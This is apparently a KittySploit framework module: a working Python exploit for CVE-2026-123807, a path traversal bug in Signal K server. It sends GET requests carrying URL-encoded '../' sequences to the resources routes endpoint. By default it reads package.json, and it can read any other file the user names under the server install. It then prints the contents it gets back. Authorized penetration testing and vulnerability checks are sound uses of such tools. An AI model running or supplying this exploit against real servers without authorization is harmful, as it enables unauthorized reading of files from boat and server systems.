#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-123807 — Signal K resources routes path traversal read."""

from __future__ import annotations

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Signal K CVE-2026-123807 package.json read",
        "description": (
            "Reads package.json via ../ traversal in "
            "/signalk/v2/api/resources/routes/."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-123807"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-123807"],
        "tags": ["signalk", "lfi", "cve-2026-123807", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["file_read"],
            "chain": {
                "suggested_followups": ["scanner/http/signalk_cve_2026_123807_detect"],
            },
        },
    }

    read_path = OptString(
        "package.json",
        "Relative file under server install (default package.json)",
        required=False,
    )

    def run(self):
        rel = str(self.read_path or "package.json").lstrip("/")
        if rel == "package.json":
            path = "/signalk/v2/api/resources/routes/..%2F..%2F..%2F..%2Fpackage.json"
        else:
            enc = rel.replace("/", "%2F")
            path = f"/signalk/v2/api/resources/routes/..%2F..%2F..%2F..%2F{enc}"
        r = self.http_request("GET", path, allow_redirects=False)
        if not r or int(r.status_code or 0) != 200:
            print_error("Traversal read failed")
            return False
        body = r.text or ""
        if '"name":"signalk-server-config"' not in body and '"signalk"' not in body.lower():
            if '"name"' not in body:
                print_error("Unexpected content")
                return False
        print_success(f"Read via {path}")
        print_status(body[:600])
        self.set_info(severity="high", cve="CVE-2026-123807", path=path)
        return True